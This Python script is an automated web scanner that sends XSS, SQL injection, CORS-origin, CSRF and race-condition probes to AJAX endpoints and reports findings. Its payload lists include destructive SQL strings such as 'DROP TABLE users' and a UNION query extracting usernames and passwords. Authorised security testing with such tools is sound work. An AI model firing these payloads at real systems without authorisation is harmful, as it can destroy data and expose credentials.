#!/usr/bin/env python3
"""
AJAX Security Testing Toolkit
Comprehensive tool for automated AJAX security assessment
"""

import requests
import json
import argparse
import threading
import time
from urllib.parse import urljoin, urlparse
from concurrent.futures import ThreadPoolExecutor
import sys

class AJAXSecurityScanner:
    def __init__(self, target_url, proxy=None, threads=5):
        self.target_url = target_url
        self.session = requests.Session()
        self.threads = threads
        
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
            
        # Disable SSL warnings for testing
        requests.packages.urllib3.disable_warnings()
        
        self.vulnerabilities = []
        
        # Common payloads
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "';alert('XSS');//",
            "\"><script>alert('XSS')</script>",
            "<svg onload=alert('XSS')>",
            "{{7*7}}",
            "${7*7}",
            "<iframe src=javascript:alert('XSS')>",
            "<%2Fscript%3E%3Cscript%3Ealert(%27XSS%27)%3C%2Fscript%3E"
        ]
        
        self.sqli_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "1' UNION SELECT null,username,password FROM users--",
            "' OR 1=1#",
            "\"; DROP TABLE users; --",
            "1; SELECT * FROM information_schema.tables--"
        ]

    def log_vulnerability(self, vuln_type, endpoint, details):
        """Log discovered vulnerabilities"""
        vulnerability = {
            'type': vuln_type,
            'endpoint': endpoint,
            'details': details,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S')
        }
        self.vulnerabilities.append(vulnerability)
        print(f"[VULNERABILITY] {vuln_type}: {endpoint}")

    def test_xss(self, endpoint, method='POST', params=None):
        """Test for XSS vulnerabilities"""
        if not params:
            return
            
        print(f"[INFO] Testing XSS on {endpoint}")
        
        for payload in self.xss_payloads:
            for param in params:
                test_params = params.copy()
                test_params[param] = payload
                
                try:
                    if method.upper() == 'POST':
                        response = self.session.post(
                            urljoin(self.target_url, endpoint),
                            json=test_params,
                            timeout=10
                        )
                    else:
                        response = self.session.get(
                            urljoin(self.target_url, endpoint),
                            params=test_params,
                            timeout=10
                        )
                    
                    if payload in response.text or payload.replace('<', '&lt;') in response.text:
                        self.log_vulnerability(
                            'Cross-Site Scripting (XSS)',
                            endpoint,
                            {
                                'parameter': param,
                                'payload': payload,
                                'method': method,
                                'response_snippet': response.text[:200]
                            }
                        )
                        break  # Found XSS, move to next parameter
                        
                except Exception as e:
                    print(f"[ERROR] XSS test failed for {endpoint}: {e}")

    def test_sqli(self, endpoint, method='POST', params=None):
        """Test for SQL injection vulnerabilities"""
        if not params:
            return
            
        print(f"[INFO] Testing SQL Injection on {endpoint}")
        
        for payload in self.sqli_payloads:
            for param in params:
                test_params = params.copy()
                test_params[param] = payload
                
                try:
                    if method.upper() == 'POST':
                        response = self.session.post(
                            urljoin(self.target_url, endpoint),
                            json=test_params,
                            timeout=10
                        )
                    else:
                        response = self.session.get(
                            urljoin(self.target_url, endpoint),
                            params=test_params,
                            timeout=10
                        )
                    
                    # Check for SQL error messages
                    error_patterns = [
                        'mysql_fetch_array',
                        'ORA-01756',
                        'Microsoft OLE DB Provider',
                        'SQLServer JDBC Driver',
                        'PostgreSQL query failed',
                        'Warning: mysql_',
                        'valid MySQL result',
                        'MySqlClient.',
                        'org.postgresql.util.PSQLException'
                    ]
                    
                    response_text = response.text.lower()
                    for pattern in error_patterns:
                        if pattern.lower() in response_text:
                            self.log_vulnerability(
                                'SQL Injection',
                                endpoint,
                                {
                                    'parameter': param,
                                    'payload': payload,
                                    'method': method,
                                    'error_pattern': pattern,
                                    'response_snippet': response.text[:200]
                                }
                            )
                            break
                            
                except Exception as e:
                    print(f"[ERROR] SQLi test failed for {endpoint}: {e}")

    def test_cors(self, endpoint):
        """Test CORS configuration"""
        print(f"[INFO] Testing CORS on {endpoint}")
        
        dangerous_origins = [
            "null",
            "http://evil.com",
            "https://evil.com",
            self.target_url + ".evil.com",
            "http://localhost:8080",
        ]
        
        for origin in dangerous_origins:
            headers = {
                'Origin': origin,
                'Access-Control-Request-Method': 'POST',
                'Access-Control-Request-Headers': 'Content-Type'
            }
            
            try:
                response = self.session.options(
                    urljoin(self.target_url, endpoint),
                    headers=headers,
                    timeout=10
                )
                
                allow_origin = response.headers.get('Access-Control-Allow-Origin')
                allow_credentials = response.headers.get('Access-Control-Allow-Credentials')
                
                if allow_origin == '*' and allow_credentials == 'true':
                    self.log_vulnerability(
                        'CORS Misconfiguration - Critical',
                        endpoint,
                        {
                            'issue': 'Wildcard origin with credentials',
                            'origin_tested': origin,
                            'allow_origin': allow_origin,
                            'allow_credentials': allow_credentials
                        }
                    )
                elif allow_origin == origin:
                    self.log_vulnerability(
                        'CORS Misconfiguration - High',
                        endpoint,
                        {
                            'issue': 'Accepts arbitrary origin',
                            'origin_tested': origin,
                            'allow_origin': allow_origin
                        }
                    )
                    
            except Exception as e:
                print(f"[ERROR] CORS test failed for {endpoint}: {e}")

    def test_csrf(self, endpoint, method='POST', params=None):
        """Test for CSRF protection"""
        print(f"[INFO] Testing CSRF protection on {endpoint}")
        
        if not params:
            return
            
        try:
            # Test without referer and origin headers
            headers = {'Content-Type': 'application/json'}
            
            if method.upper() == 'POST':
                response = self.session.post(
                    urljoin(self.target_url, endpoint),
                    json=params,
                    headers=headers,
                    timeout=10
                )
            else:
                response = self.session.get(
                    urljoin(self.target_url, endpoint),
                    params=params,
                    headers=headers,
                    timeout=10
                )
            
            # If request succeeds without CSRF token, it's vulnerable
            if response.status_code == 200:
                # Check if response indicates successful action
                success_indicators = ['success', 'updated', 'created', 'deleted']
                response_text = response.text.lower()
                
                if any(indicator in response_text for indicator in success_indicators):
                    self.log_vulnerability(
                        'Cross-Site Request Forgery (CSRF)',
                        endpoint,
                        {
                            'method': method,
                            'status_code': response.status_code,
                            'issue': 'No CSRF protection detected'
                        }
                    )
                    
        except Exception as e:
            print(f"[ERROR] CSRF test failed for {endpoint}: {e}")

    def test_race_condition(self, endpoint, method='POST', params=None, num_requests=10):
        """Test for race conditions"""
        print(f"[INFO] Testing race conditions on {endpoint}")
        
        if not params:
            return
            
        results = []
        
        def make_request():
            try:
                if method.upper() == 'POST':
                    response = self.session.post(
                        urljoin(self.target_url, endpoint),
                        json=params,
                        timeout=10
                    )
                else:
                    response = self.session.get(
                        urljoin(self.target_url, endpoint),
                        params=params,
                        timeout=10
                    )
                
                results.append({
                    'status_code': response.status_code,
                    'response_text': response.text,
                    'timestamp': time.time()
                })
            except Exception as e:
                results.append({'error': str(e)})
        
        # Execute concurrent requests
        with ThreadPoolExecutor(max_workers=num_requests) as executor:
            futures = [executor.submit(make_request) for _ in range(num_requests)]
            for future in futures:
                future.result()
        
        # Analyze results for inconsistencies
        status_codes = [r.get('status_code') for r in results if 'status_code' in r]
        unique_responses = set([r.get('response_text', '')[:50] for r in results if 'response_text' in r])
        
        if len(set(status_codes)) > 1:
            self.log_vulnerability(
                'Race Condition',
                endpoint,
                {
                    'issue': 'Inconsistent status codes',
                    'status_codes': list(set(status_codes)),
                    'total_requests': num_requests
                }
            )
        
        if len(unique_responses) > 2:  # Allow for some variation
            self.log_vulnerability(
                'Race Condition',
                endpoint,
                {
                    'issue': 'Inconsistent responses',
                    'unique_responses_count': len(unique_responses),
                    'total_requests': num_requests
                }
            )

    def scan_endpoint(self, endpoint_config):
        """Scan a single endpoint for all vulnerabilities"""
        endpoint = endpoint_config['endpoint']
        method = endpoint_config.get('method', 'POST')
        params = endpoint_config.get('params', {})
        
        print(f"\n[SCANNING] {method} {endpoint}")
        
        # Run all tests
        self.test_xss(endpoint, method, params)
        self.test_sqli(endpoint, method, params)
        self.test_cors(endpoint)
        self.test_csrf(endpoint, method, params)
        self.test_race_condition(endpoint, method, params)

    def generate_report(self):
        """Generate security assessment report"""
        print("\n" + "="*60)
        print("AJAX SECURITY ASSESSMENT REPORT")
        print("="*60)
        
        if not self.vulnerabilities:
            print("No vulnerabilities found.")
            return
        
        # Group vulnerabilities by type
        vuln_groups = {}
        for vuln in self.vulnerabilities:
            vuln_type = vuln['type']
            if vuln_type not in vuln_groups:
                vuln_groups[vuln_type] = []
            vuln_groups[vuln_type].append(vuln)
        
        # Print summary
        print(f"Total vulnerabilities found: {len(self.vulnerabilities)}")
        for vuln_type, vulns in vuln_groups.items():
            print(f"  {vuln_type}: {len(vulns)}")
        
        # Print detailed findings
        print("\nDETAILED FINDINGS:")
        print("-" * 40)
        
        for vuln_type, vulns in vuln_groups.items():
            print(f"\n{vuln_type.upper()}:")
            for i, vuln in enumerate(vulns, 1):
                print(f"  {i}. Endpoint: {vuln['endpoint']}")
                print(f"     Details: {vuln['details']}")
                print(f"     Found: {vuln['timestamp']}")
                print()

def main():
    parser = argparse.ArgumentParser(description='AJAX Security Testing Toolkit')
    parser.add_argument('target', help='Target URL (e.g., https://example.com)')
    parser.add_argument('--config', help='JSON config file with endpoints to test')
    parser.add_argument('--proxy', help='Proxy URL (e.g., http://127.0.0.1:8080)')
    parser.add_argument('--threads', type=int, default=5, help='Number of threads (default: 5)')
    
    args = parser.parse_args()
    
    # Default endpoints if no config provided
    default_endpoints = [
        {
            'endpoint': '/api/search',
            'method': 'POST',
            'params': {'query': 'test', 'type': 'all'}
        },
        {
            'endpoint': '/api/user/profile',
            'method': 'POST',
            'params': {'name': 'test', 'email': 'test@test.com'}
        },
        {
            'endpoint': '/api/comment',
            'method': 'POST',
            'params': {'content': 'test comment', 'postId': '1'}
        }
    ]
    
    # Load endpoints from config file if provided
    if args.config:
        try:
            with open(args.config, 'r') as f:
                endpoints = json.load(f)
        except Exception as e:
            print(f"Error loading config file: {e}")
            return
    else:
        endpoints = default_endpoints
    
    # Initialize scanner
    scanner = AJAXSecurityScanner(args.target, args.proxy, args.threads)
    
    print(f"Starting AJAX security scan of {args.target}")
    print(f"Testing {len(endpoints)} endpoints...")
    
    # Scan all endpoints
    for endpoint_config in endpoints:
        scanner.scan_endpoint(endpoint_config)
    
    # Generate report
    scanner.generate_report()

if __name__ == "__main__":
    main()